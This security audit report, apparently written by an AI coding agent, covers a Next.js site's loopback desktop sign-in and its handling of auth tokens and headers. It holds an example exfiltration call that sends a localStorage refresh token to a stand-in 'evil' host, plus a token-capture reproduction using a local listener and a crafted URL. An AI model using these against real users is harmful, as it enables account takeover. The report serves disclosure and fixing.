# Web/landing — security findings (2026-11-04)

Surface: `Web/landing/` (Next.js 15.5.28 app router, Firebase Auth 12.10.0, Netlify) and the Desktop loopback hand-off.
Worktree `.claude/worktrees/quirky-payne-a0d20d`, read-only. Paths below are relative to the repo root.
`docs/engineering/PR-RULES.md` is not on this branch (it lives on `chore/pr-gate`, PR #105), so every "PR-RULES mapping" is a proposal.

### WEB-1 /desktop-signin hands a fresh Firebase ID token to any loopback port named in the URL, with no user action — High (confidence: high)
Where: `Web/landing/src/app/desktop-signin/page.tsx:27-36`, `Web/landing/src/lib/desktop-signin.ts:4-9`, `Desktop/src-tauri/src/auth.rs:45-59`
Actor → boundary: T7 (another process on the host) and T3 (another OS user on a shared machine; loopback is host-wide, not per-user) → B7 (abuse case AC11)
What is wrong:
The page reads `port` and `state` from the query string, and as soon as Firebase reports a signed-in user (which happens immediately for anyone already signed in to the site — Firebase persists sessions in IndexedDB indefinitely) it mints a new ID token and navigates to `http://127.0.0.1:<port>/callback?state=<state>&firebaseToken=<token>`. Nothing proves that the user started this hand-off: no click, no account shown, and `state` is chosen by whoever built the URL (the web side never verifies it; only the Desktop app does). The host is fixed to 127.0.0.1 (no open redirect), but *who listens there* is not under our control.
Why it matters / attack scenario:
1. Attacker runs a listener on 127.0.0.1:4321 on the victim's machine: a malicious or sandboxed app, a WSL/container process, or another OS user on a shared PC/lab machine (every user shares loopback).
2. Attacker gets the victim's default browser to open `https://yiglychecker.kharagedition.com/desktop-signin?port=4321&state=aaaaaaaaaaaaaaaa` (a link in chat/email, `window.open` from any site, or `start <url>` from the local process).
3. The victim is already signed in to the website; the page sends a one-hour Firebase ID token to the listener without any click.
4. The listener POSTs it to `/v1/auth/login` (public endpoint, `backend/src/modules/auth/auth.service.ts:18-62`) and receives our access token plus a 30-day refresh token (`backend/src/utils/jwt.ts:13-19`): full account (documents, quota, profile) until the refresh token expires; there is no server-side revocation (`auth.controller.ts:24-32`).
On a shared computer the same code path also sends the *previous* user's account to the Desktop app of whoever clicks "Sign in with your browser" next, because the page never shows which account it is about to hand over.
Proof:
```ts
// page.tsx:27-36 — fires for an already-signed-in user, no click, attacker-chosen target/state
useEffect(() => {
  if (!target) return;
  return onAuthStateChanged(auth, async (user) => {
    if (!user) return;
    const token = await user.getIdToken(true);
    window.location.replace(`${target}&firebaseToken=${encodeURIComponent(token)}`);
  });
}, [target]);
```
Source: `useSearchParams()` → `loopbackTarget()` (validates only that port is 1024–65535 and state is 16–128 url-safe chars) → sink `window.location.replace` with the ID token. Localhost reproduction: `python -m http.server 4321` (logs every request line), sign in to the site in the browser, then open `/desktop-signin?port=4321&state=aaaaaaaaaaaaaaaa`; the token appears in the server log with no interaction. A vitest for the fix: render `DesktopSignIn` with a signed-in mock `auth` and assert `location.replace` is NOT called until the "Continue to Yigly Desktop" button is clicked.
How to fix:
Short term (one PR, no backend change): never auto-send; show the account and require a click.
```tsx
const [armed, setArmed] = useState(false);
useEffect(() => onAuthStateChanged(auth, setUser), []);
...
{user && !armed && (
  <>
    <p>Sign in to Yigly Desktop as <b>{user.email}</b>?</p>
    <button onClick={() => setArmed(true)}>Continue to Yigly Desktop</button>
    <button onClick={() => signOut(auth)}>Use a different account</button>
  </>
)}
useEffect(() => { if (armed && user) send(user); }, [armed, user]);
```
Proper fix (RFC 8252 §8.12 + PKCE; closes the "someone else listens on the port" class entirely): the Desktop app generates `code_verifier` and puts `code_challenge` in the sign-in URL; the web page POSTs `{firebaseToken, code_challenge}` to a new `POST /v1/auth/desktop/code` and receives a one-time 60 s code; the browser redirects to the loopback with only that code; the app exchanges `{code, code_verifier}` at `POST /v1/auth/desktop/token` for the JWT pair. A loopback thief then holds a code it cannot redeem.
Test to add: `Web/landing/src/lib/__tests__/desktop-signin.test.ts` — (a) no navigation before the confirm click; (b) with PKCE, the loopback URL contains no `firebaseToken` parameter. Backend: `tests/unit/security/desktop-code.test.ts` — a code redeemed with the wrong verifier, twice, or after 60 s is refused.
Standard: ASVS 4.0 V3.5.2/V3.5.3 (token handling), V13.2; OWASP Top 10:2025 A01 Broken Access Control / A07 Identification & Authentication Failures; RFC 8252 §8.12
Variants: none on the web (only one loopback hand-off page). Same pattern would apply to any future "sign in on another device" page.
PR-RULES mapping: no rule covers this — propose: "A page or endpoint that forwards a credential or token to a target taken from the request (port, URL, deep link) needs an explicit user confirmation and a proof-of-possession (PKCE/state bound to the initiator) in the same PR."

### WEB-2 Firebase ID token travels in a GET query string to the loopback (browser history, logs) — Medium (confidence: high)
Where: `Web/landing/src/app/desktop-signin/page.tsx:34`, `Desktop/src-tauri/src/auth.rs:7,45-59`
Actor → boundary: T7 → B7 (AC11); also anyone who later reads the browser history on a shared machine (T3)
What is wrong: the token is a URL parameter of a top-level navigation. It is written to the browser's history and omnibox suggestions, synced history (Chrome/Edge sync), the loopback server's log line, and, if the port is stale and another local dev server answers (e.g. `next dev` on 3000, Vite on 5173), that server's console. `Referrer-Policy` is not set either (WEB-4), though the 127.0.0.1 page the Desktop serves links nowhere, which limits that.
Why it matters: a one-hour token exchangeable for a 30-day refresh token sits in plain text in places designed to be searched and synced.
Proof: `window.location.replace(`${target}&firebaseToken=${encodeURIComponent(token)}`)`; the Desktop parses `GET /callback?state=..&firebaseToken=..` from the request line (`auth.rs:46-58`).
How to fix: with the PKCE flow in WEB-1 only a short-lived one-time code is in the URL (acceptable per RFC 8252). Without PKCE, submit a `<form method="post" action="http://127.0.0.1:<port>/callback">` with hidden `state`/`firebaseToken` fields and have `auth.rs` read the body (`Content-Length` + urlencoded) instead of the request line; POST bodies are not kept in history.
Test to add: Rust unit test in `auth.rs` that `parse_callback` accepts a POST body and ignores `firebaseToken` on the request line; vitest that the page submits a form rather than navigating with the token in the URL.
Standard: ASVS 4.0 V3.5.3 / V8.3.1 (sensitive data in URL); Top 10:2025 A02 Security Misconfiguration
Variants: none found (`grep` for `token` in `href`/`location` across `src/` hits only this line).
PR-RULES mapping: no rule covers this — propose: "Tokens, codes and secrets never go in a URL query string; use a POST body or a header."

### WEB-3 Both JWTs live in localStorage for up to 30 days, no rotation or revocation — Medium (confidence: high)
Where: `Web/landing/src/lib/auth.ts:35-65,70-81` (store/read), `src/lib/api-client.ts:37,61` (refresh writes back), `src/contexts/AuthContext.tsx:190,234-245,297-307` (trusts stored tokens on load); backend `auth.service.ts:64-90`, `auth.controller.ts:24-32`, `utils/jwt.ts:13-19`
Actor → boundary: T5 (compromised npm dependency in the browser bundle) or any future XSS → B1/B7 (AC14)
What is wrong: `yigly_access_token`, `yigly_refresh_token`, `yigly_user` are plain localStorage keys readable by any script on the origin. The refresh token is valid 30 days, is never rotated (`refresh()` returns only a new access token), and logout is stateless, so a copied refresh token keeps working after the user signs out. There is no CSP (WEB-4) to shrink the script surface. No XSS sink was found today (checklist 1), so this is impact amplification, not a vulnerability on its own. Also, `refresh()` only checks that the Firestore `users` doc exists, so disabling a Firebase account leaves web sessions alive for up to 30 days.
Why it matters / attack scenario: one malicious release of any of the 14 direct client dependencies (framer-motion, lucide-react, react-hot-toast, tiptap, …) → `fetch('https://evil/?'+localStorage.yigly_refresh_token)` → 30 days of full account access from anywhere; sign-out does not help the user.
Proof: `localStorage.setItem(REFRESH_TOKEN_KEY, refreshToken)` (auth.ts:44); `auth.ts:54-55` even logs the first 20 characters of the access token to the console on a storage-verification failure.
How to fix (in order of value):
1. Backend: rotate the refresh token on every `/v1/auth/refresh` and keep a per-user `tokenVersion` (or jti deny-list) in Firestore so `/logout` and "disable account" end sessions.
2. Web: keep the access token in memory only (AuthContext state) and only the refresh token in storage; or move the refresh token to an `HttpOnly; Secure; SameSite=Strict` cookie set by the backend for the refresh endpoint (needs `credentials: 'include'` and an explicit CORS origin list, which `env.CORS_ORIGINS` already supports).
3. Remove the token-prefix logging in `auth.ts:42-59`.
Test to add: backend `tests/unit/security/refresh-rotation.test.ts` — the old refresh token is refused after one use and after `/logout`; web vitest — `storeTokens` never writes the access token to storage.
Standard: ASVS 4.0 V3.2.3, V3.3.1, V3.5.2; Top 10:2025 A07
Variants: `yigly_user` (email, name, picture) is also in localStorage — low value. Android/iOS/Desktop storage is covered by their own surfaces.
PR-RULES mapping: no rule covers this — propose: "Session credentials are rotated on refresh and revocable server-side; the web keeps the access token in memory."

### WEB-4 No security headers at all: no CSP, no frame-ancestors/X-Frame-Options, no Referrer-Policy, HSTS not declared — Medium (confidence: high)
Where: `netlify.toml:1-8` (no `[[headers]]`), `Web/landing/next.config.ts:4-25` (no `headers()`), `Web/landing/public/` (no `_headers` file), no `<meta http-equiv>` in `src/app/layout.tsx`
Actor → boundary: T1 (any website) → B1/B7 (clickjacking; token-leak amplification for WEB-3)
What is wrong: nothing limits where scripts load from, who can frame `/writing`, `/desktop-signin` or `/writing/profile`, or what referrer the browser sends. Netlify adds HSTS only when it is turned on in the site's HTTPS settings — not provable from the repo.
Why it matters: (a) with framing allowed, an attacker page can overlay the editor's delete-document or profile-consent controls (clickjacking); the sign-in flows use popups, so credential clickjacking is limited. (b) Without a CSP, a future XSS or a compromised dependency can exfiltrate the localStorage tokens anywhere (WEB-3). (c) Without `Referrer-Policy`, any outbound link from a page whose URL carries parameters (today only `/desktop-signin?port&state`) leaks that URL.
Proof: `grep -rniE "Content-Security-Policy|X-Frame-Options|frame-ancestors|Referrer-Policy|Strict-Transport" Web/landing/src Web/landing/next.config.ts netlify.toml Web/landing/public` → no matches.
How to fix (`netlify.toml`; Netlify applies these to every route, including the Next server function):
```toml
[[headers]]
  for = "/*"
  [headers.values]
    Content-Security-Policy = "default-src 'self'; script-src 'self' 'unsafe-inline' https://apis.google.com; connect-src 'self' https://yiglychecker-api-db06ea020fe1.herokuapp.com https://*.googleapis.com https://*.firebaseapp.com; img-src 'self' data: https://*.googleusercontent.com https://*.google.com; style-src 'self' 'unsafe-inline'; font-src 'self'; frame-src https://yigly-checker.firebaseapp.com https://accounts.google.com; frame-ancestors 'none'; base-uri 'self'; form-action 'self' http://127.0.0.1:*; object-src 'none'"
    X-Frame-Options = "DENY"
    Referrer-Policy = "strict-origin-when-cross-origin"
    X-Content-Type-Options = "nosniff"
    Permissions-Policy = "camera=(), microphone=(), geolocation=()"
    Strict-Transport-Security = "max-age=31536000; includeSubDomains"
```
`'unsafe-inline'` for scripts is needed today for the theme bootstrap (`layout.tsx:70`) and JSON-LD; replace with a nonce via `headers()` in `next.config.ts` or a `middleware.ts` later. `frame-src` must include the Firebase auth domain (`signInWithPopup` uses an iframe for the handler). `form-action http://127.0.0.1:*` is only needed if WEB-2 is fixed with a POST form.
Test to add: `Web/landing/tests/headers.test.ts` that parses `netlify.toml` and asserts the headers exist for `/*`; a smoke step in `deploy-web.yml` (`curl -sI "$URL" | grep -i content-security-policy`).
Standard: ASVS 4.0 V14.4.3 (CSP), V14.4.7 (frame-ancestors), V14.4.6 (Referrer-Policy), V9.1.1/V9.2 (HSTS); Top 10:2025 A02
Variants: the backend sets a helmet CSP (`backend/src/app.ts`); the website does not.
PR-RULES mapping: no rule covers this — propose: "Every deployed web surface ships CSP, frame-ancestors, Referrer-Policy and HSTS; the deploy smoke test checks them."

### WEB-5 Deploy pipeline runs an unpinned `netlify-cli@27` with the Netlify token, and actions are pinned by tag — Low (confidence: high)
Where: `.github/workflows/deploy-web.yml:29,50,53,104,107,119,133`
Actor → boundary: T5 (npm/GitHub supply chain) → B6 (AC12)
What is wrong: `npx --yes "$NETLIFY_CLI"` with `NETLIFY_CLI: netlify-cli@27` resolves the newest 27.x at run time with `NETLIFY_AUTH_TOKEN` in the environment; `actions/checkout@v5` and `actions/setup-node@v5` are movable tags. A malicious patch release or a moved tag runs with the site token (deploy any content to the production site). No secret is echoed (`jq 'del(.logs)'` prints only URLs/ids); `permissions: contents: read` and the fork guard are good. `workflow_dispatch` can publish any branch to production with no environment approval.
Proof: `NETLIFY_CLI: netlify-cli@27` (line 29); `uses: actions/checkout@v5` (line 50).
How to fix: `NETLIFY_CLI: netlify-cli@27.x.y` (exact; bumped by Dependabot) or add it to `Web/landing` devDependencies so `npm ci` + the lockfile pin it; pin actions by commit SHA (`actions/checkout@<sha> # v5.0.0`) and let `.github/dependabot.yml` bump them. Consider `environment: production` with required reviewers for the `deploy` job.
Test to add: a lint step (e.g. `zizmor`, or a 5-line script) failing on `uses:` lines without a 40-hex SHA.
Standard: ASVS 4.0 V14.2.1/V14.2.4; Top 10:2025 A03 Software Supply Chain Failures
Variants: check the same in `deploy-backend.yml`, `deploy-android.yml`, `sync-heroku-config.yml` (CI surface).
PR-RULES mapping: no rule covers this — propose: "Workflows pin actions by SHA and CLIs by exact version."

### WEB-6 Vulnerable dependency versions in the web lockfile (tiptap, nested postcss, grpc-js) — Low (confidence: medium)
Where: `Web/landing/package-lock.json` — `@tiptap/core` 2.27.2 (and all `@tiptap/*`), `next/node_modules/postcss` 8.4.31 (nested, build-time), `@grpc/grpc-js` 1.9.16 (via `firebase`), `firebase` 12.10.0, `next` 15.5.28. (`node_modules` is not installed in the worktree, so the tiptap source was not inspected; reachability is argued from the app code paths.)
Actor → boundary: T5 → B3 (tiptap), B6 (postcss, build only)
What is wrong and reachability (checklist 9):
- **tiptap `mergeAttributes()` `__proto__`** — not reachable today. All `setContent`/`insertContent` calls take ProseMirror JSON built from plain text (`doc-text.ts:24-35,43-63`) or the user's own `richContent` (`useDocuments.ts:59-70,102`). `richContent` goes through `editor.schema.nodeFromJSON(json)`, which keeps only attributes declared in the schema (StarterKit + TextAlign), so a `"__proto__"` key in stored JSON never reaches `mergeAttributes`. No HTML string is ever passed to `setContent`; no `parseHTML`/`transformPastedHTML` override; no Link extension (`EditorApp.tsx:88-96`). Pasted HTML goes through ProseMirror's DOMParser with the same schema filter.
- **postcss `</style>` / file read** — 8.4.31 is only the copy Next bundles for its own build step and only parses our own CSS; not reachable at runtime.
- **@grpc/grpc-js** — pulled by `firebase` for Firestore/Node; the browser bundle imports only `firebase/app` and `firebase/auth` (`src/lib/firebase.ts:5-6`), so it is not shipped.
How to fix: `npm update @tiptap/core @tiptap/react @tiptap/starter-kit @tiptap/extension-text-align @tiptap/extension-placeholder @tiptap/pm` to the patched 2.x; `npm update next` (drops the nested postcss); `npm update firebase`. Add `npm audit --omit=dev --audit-level=high` to the `lint` job in `deploy-web.yml`.
Test to add: the CI audit step; a vitest that `nodeFromJSON({type:"paragraph",attrs:{__proto__:{onerror:"x"}},content:[…]})` renders no `onerror` attribute (locks in the schema-filter assumption).
Standard: ASVS 4.0 V14.2.1; Top 10:2025 A03
Variants: run the same audit for `backend/`.
PR-RULES mapping: no rule covers this — propose: "PR Gate fails on `npm audit --omit=dev` high/critical in any package."

### WEB-7 Firebase Auth sign-up is unprotected on the client (no App Check / reCAPTCHA); unverified accounts get full backend sessions — Low (confidence: medium; console settings not visible, THREAT-MODEL §6)
Where: `Web/landing/src/lib/email-auth.ts:36-46`, `src/lib/firebase.ts:9-16,39` (no `initializeAppCheck`), backend `auth.service.ts:28-47` (issues tokens regardless of `email_verified`)
Actor → boundary: T1 → B1 (AC8)
What is wrong: `createUserWithEmailAndPassword` runs with the public API key; nothing in the repo enables App Check or reCAPTCHA. The backend issues the JWT pair to unverified email accounts (SIGN_IN.md: they stay on Free, which only caps spend per account; each throwaway account still burns the free LLM quota). `createEmailAccount` reveals account existence through `auth/email-already-in-use` (inherent to sign-up; password reset is correctly uniform at `email-auth.ts:48-56`).
How to fix: enable Firebase App Check (reCAPTCHA Enterprise) and `initializeAppCheck()` in `firebase.ts`; in the backend, require `email_verified === true` (or provider `google.com`) before any LLM route, or give unverified accounts only the anonymous `/v1/try` quota; turn on "Email enumeration protection" in the Firebase console.
Test to add: backend `tests/unit/security/unverified-email.test.ts` — a login with `email_verified:false` yields a token the quota middleware refuses on `/v1/grammar`.
Standard: ASVS 4.0 V2.1.x / V11.1.4 (anti-automation); Top 10:2025 A07
Variants: Android and iOS sign-up use the same Firebase project.
PR-RULES mapping: no rule covers this — propose: "New auth providers or sign-up paths ship with anti-automation (App Check / Play Integrity / DeviceCheck) in the same PR."

### WEB-8 Analytics anonId is a permanent cross-sign-in identifier with no consent gate — Info (confidence: high)
Where: `Web/landing/src/lib/analytics.ts:48-60,219`, `src/lib/feedback.ts:81`, `src/components/AnalyticsTracker.tsx:42-53`
Actor → boundary: — → B5 (AC10, privacy)
What is wrong: `yigly.anonId` is a `crypto.randomUUID()` kept "for good (across sign-in and sign-out)" and sent with every event batch together with the Bearer token, so anonymous browsing before sign-in and after sign-out is linkable to the account server-side. There is no consent banner; the tracker starts on first paint. No user text is sent (call sites pass names/ids/codes only; `error_shown` sends codes), no third-party script is loaded, fonts are self-hosted via `next/font`. The feedback sheet tells the user their text is sent (`i18n/messages/feedback.ts:13,21,50`, EN and BO).
How to fix: reset `anonId` on sign-out (or derive it per sign-in session), document it in the privacy policy, and gate non-essential events behind the profile `consent` field that already exists (`profile-store.ts:61`).
Standard: ASVS 4.0 V8.3.x; GDPR Art. 6/7 if EU users
PR-RULES mapping: no rule covers this — propose: "Identifiers sent to analytics are listed in FEEDBACK-AND-TRACKING.md with their retention."

## Answers to checklist items 1-10

1. **XSS** — No issue found. The only two `dangerouslySetInnerHTML` uses are constant strings: the theme bootstrap (`layout.tsx:70` ← `lib/theme.ts:11`, interpolates a hard-coded key) and JSON-LD (`seo/StructuredData.tsx:9-16`), whose data comes entirely from `data/tools.ts`, `data/faq.ts`, `lib/site.ts`, `lib/config.ts` (author-controlled, build-time) and which escapes `<` → `<`, so `</script>` cannot break out. `grep` for `innerHTML|insertAdjacentHTML|document.write|new Function|eval(|srcdoc|window.open|postMessage` across `src/` → nothing. All dynamic `href`s are `Link`s to constant paths or the `PLAY_STORE_URL`/`APP_STORE_URL`/`TERMS_URL`/`PRIVACY_URL` constants. Model output (corrections, explanations, variations, translations, generated text) is rendered as JSX text (`FreeTryWidget.tsx:213-262`, `ReviewPanel.tsx`) or inserted into tiptap as `{type:"text", text}` nodes (`doc-text.ts:24-35`), never as HTML. `highlights.ts:33,38-41` creates decorations with class names and `data-issue` ids generated client-side (`i${++nextId}`), not model strings. Offsets from the model are mapped through `posAt`/`offsetAt` on paragraph text and rejected when `textBetween(from,to) !== original` (`useReview.ts:232`), so a bad offset cannot land outside the document. `richContent` is a *JSON string* (serialized TipTap doc, `api-types.ts:205-214`); the server only checks `string.max(400_000)` (`document.schema.ts:4`), but the web loads it through `schema.nodeFromJSON` and discards it unless its text equals `content` (`useDocuments.ts:59-70`), so `<img onerror>` stored in it becomes a text node at most, and documents are only returned to their owner (`document.controller.ts:10`, uid-scoped). No markdown renderer. No admin/feedback viewing page exists on the web.
2. **Token storage and session** — See WEB-3. Both JWTs and the user object are in localStorage (`auth.ts:23-25,43-44`); AuthContext trusts them on load without re-checking Firebase (`AuthContext.tsx:297-307`). Concurrent 401s share one refresh through `refreshPromise` (`api-client.ts:18-74`) — no issue. Any refresh failure, including a transient 5xx or network error, clears tokens and navigates to `/?auth=expired` (`api-client.ts:21-26,51-55,63-67`) — availability only; the `auth=expired` param is never read by any page. Sign-out clears localStorage and calls `firebaseSignOut` (`auth.ts:343-352`); Firebase persistence is the SDK default (IndexedDB, indefinite). The backend never rotates or revokes refresh tokens, `/logout` is a no-op (`auth.controller.ts:24-32`), and `refresh()` checks only that the Firestore user doc exists (`auth.service.ts:76-80`).
3. **Desktop sign-in page** — See WEB-1 and WEB-2. Port/state come from the query string (`page.tsx:22-23`); `loopbackTarget` enforces `^\d{4,5}$`, 1024–65535 and a 16–128 char url-safe state (`desktop-signin.ts:4-9`) and hard-codes `http://127.0.0.1:<n>/callback` — no open redirect. What is sent is the **Firebase ID token** (not our JWT pair), by a top-level **GET** navigation (`window.location.replace`), not fetch (so no CORS mode question; the loopback page is rendered). `state` is round-tripped to the Desktop, which checks it (`auth.rs:52-54`), but the web never binds it to the user's session, so an attacker-chosen state passes the web side. The page is `robots: noindex` (`desktop-signin/layout.tsx:6`) and absent from `sitemap.ts`; `robots.ts:8` allows `/` so a crawler can still fetch it, but the meta tag keeps it out of results. **Yes: a malicious URL opened in an already-signed-in browser delivers the token to whoever listens on that loopback port (T7/T3 → B7).** The Desktop side is sound: binds `127.0.0.1:0` (random port, loopback only, `auth.rs:68`), random UUID v4 state, one-shot (`wait()` returns on the first valid callback, lines 84-98), 300 s timeout, 5 s read timeout, 404 for anything else.
4. **Open redirects** — No issue found. `grep` for `router.push|router.replace|searchParams|window.location` → the only param-driven navigation is WEB-1 (host fixed). `[tool]/page.tsx` uses `dynamicParams = false` with a static slug list (lines 15-19, 35-36). `email-auth.ts` uses password sign-in, `sendEmailVerification` and `sendPasswordResetEmail` with **no** `actionCodeSettings` (Firebase default continue URL, no `handleCodeInApp`), and there is no email-link sign-in, so no `emailForSignIn` storage exists. `api-client.ts:24` redirects to the constant `/?auth=expired`.
5. **Firebase config exposure** — Expected inlining (`firebase.ts:9-16`; `deploy-web.yml:80-85` from repository *variables*, not secrets). The web never touches Firestore or Storage: `grep getFirestore|collection(|getStorage` → nothing; only `firebase/app` and `firebase/auth` are imported. Sign-in methods in code: Google popup (`auth.ts:165-214`, `prompt: select_account`), email+password sign-in/sign-up with verification mail and password reset (`email-auth.ts`). No Apple, phone, email-link or anonymous sign-in. The risk is Firebase-Auth abuse only (WEB-7).
6. **CSP / headers** — None anywhere (WEB-4). `next.config.ts` has only `env` and `images.remotePatterns` (googleusercontent/google.com, used by the Avatar `next/image`; the picture URL comes from the backend login response, which mirrors the Firebase token claim).
7. **API calls** — `API_BASE_URL` = `NEXT_PUBLIC_API_BASE_URL` or the hard-coded Heroku URL (`config.ts:4-6`); every `fetch` in `api-client.ts`, `auth.ts`, `free-try.ts`, `feedback.ts`, `analytics.ts` targets `${API_BASE_URL}`; the Bearer token is never sent to another origin. No `credentials:` option anywhere (header-based auth, so no CSRF surface). `X-Request-ID` is a client UUID v4 (`analytics.ts:34-44`) and is in the backend CORS allow-list (`app.ts:67`). Free try: the client caps input at 300 chars (`free-try.ts:7`, `FreeTryWidget.tsx:147`) and has **no** client-side daily counter; the limit is purely server-side (`FREE_TRY_LIMIT` handling at `FreeTryWidget.tsx:133`), which is the right place. The lead's "client-side daily limit in localStorage" does not exist in this code.
8. **Analytics / privacy** — WEB-8. `uuid()` prefers `crypto.randomUUID`, falls back to `getRandomValues`, then `Math.random` (only in non-secure contexts, never in production over HTTPS). No consent gating. No GA/gtag/Hotjar/GTM (`grep` → nothing); fonts through `next/font/google` are self-hosted at build. Feedback sends `inputText`/`outputText`/`expectedText`/`suggestions`/`documentTitle` clipped to 10k/20k/200 (`feedback.ts:55-79`) and the sheet copy says so explicitly (`messages/feedback.ts:13,21,50`).
9. **Dependencies** — WEB-6: the three scanner leads are present in the lockfile but none is reachable from untrusted input in this app (schema-filtered JSON only; build-time postcss; grpc not bundled). Upgrade anyway and add the audit to CI.
10. **Build/infra** — `netlify.toml`: build base/publish/plugin only; no redirects, no functions, no headers (WEB-4). `deploy-web.yml`: secrets are `NETLIFY_AUTH_TOKEN`/`NETLIFY_SITE_ID`, never echoed; Firebase values are repo variables; `jq 'del(.logs)'` prints only URLs and ids; `permissions: contents: read`; fork guard; actions by tag and `netlify-cli@27` floating (WEB-5); `workflow_dispatch` can publish any branch to production with no environment approval.

## Rejected candidates

- **Open redirect on /desktop-signin** — rejected: `loopbackTarget` hard-codes `http://127.0.0.1:<n>/callback`; only the port and state are user data. The real problem is the listener, not the host (WEB-1).
- **Framing /desktop-signin to harvest the token silently** — not a separate finding: Chrome 115+, Firefox and Safari partition third-party IndexedDB, so an iframed page sees no Firebase session; the top-level navigation in WEB-1 already works without framing. `frame-ancestors` is still recommended (WEB-4).
- **JSON-LD `</script>` injection** — rejected: data is static and `<` is escaped (`StructuredData.tsx:13`).
- **Stored XSS through `richContent`** — rejected: TipTap JSON parsed through the ProseMirror schema, owner-only, and discarded when it disagrees with `content`; worst case is a self-inflicted CSS value in `text-align` (TextAlign renders `style="text-align: <attr>"`, so a user can store `left;background:url(...)` in their own document). Self-only, Info at most.
- **Model offsets applied without bounds** (AC6 on the web) — rejected: `posAt` clamps to the paragraph, `textBetween(from,to) === original` is required before a suggestion is kept (`useReview.ts:232`), and `highlights.ts:30` drops decorations outside `doc.content.size`.
- **Avatar `picture` from the token as `next/image` src** — rejected: a self-set `photoURL` on a non-allow-listed host only makes `next/image` throw for that user; `<img>` does not run `javascript:` URLs.
- **`firebase.ts` authDomain override** — rejected: only when `hostname === "localhost"`.
- **`api-client.request` unwrapping `keys.length === 1 ? data[keys[0]] : data`** — functional quirk, not security.
- **Sign-up email enumeration** — folded into WEB-7; inherent to email sign-up and documented as a product decision in `SIGN_IN.md`; the reset flow is correctly uniform.
- **`handleRedirectResult` / `refreshAccessToken` in `auth.ts`** — dead code (AuthContext uses `apiClient.login`; api-client has its own refresh); no sink; worth deleting for clarity, not a finding.
- **Desktop loopback accepting a GET from any local origin** — rejected: the port is random and the state is a UUID v4 the browser only learns from the Desktop-built URL; a stranger cannot forge a valid callback. The gap is the reverse direction (web → wrong listener), WEB-1.
- **AuthContext reusing stored tokens for a different Firebase user** (`AuthContext.tsx:237-245` does not compare `storedUser.uid` with `firebaseUser.uid`) — rejected as its own finding: reaching it requires a second Google sign-in in the same browser without a sign-out, which the UI does not offer; both accounts share the browser anyway. Worth an equality check in the WEB-1 PR.
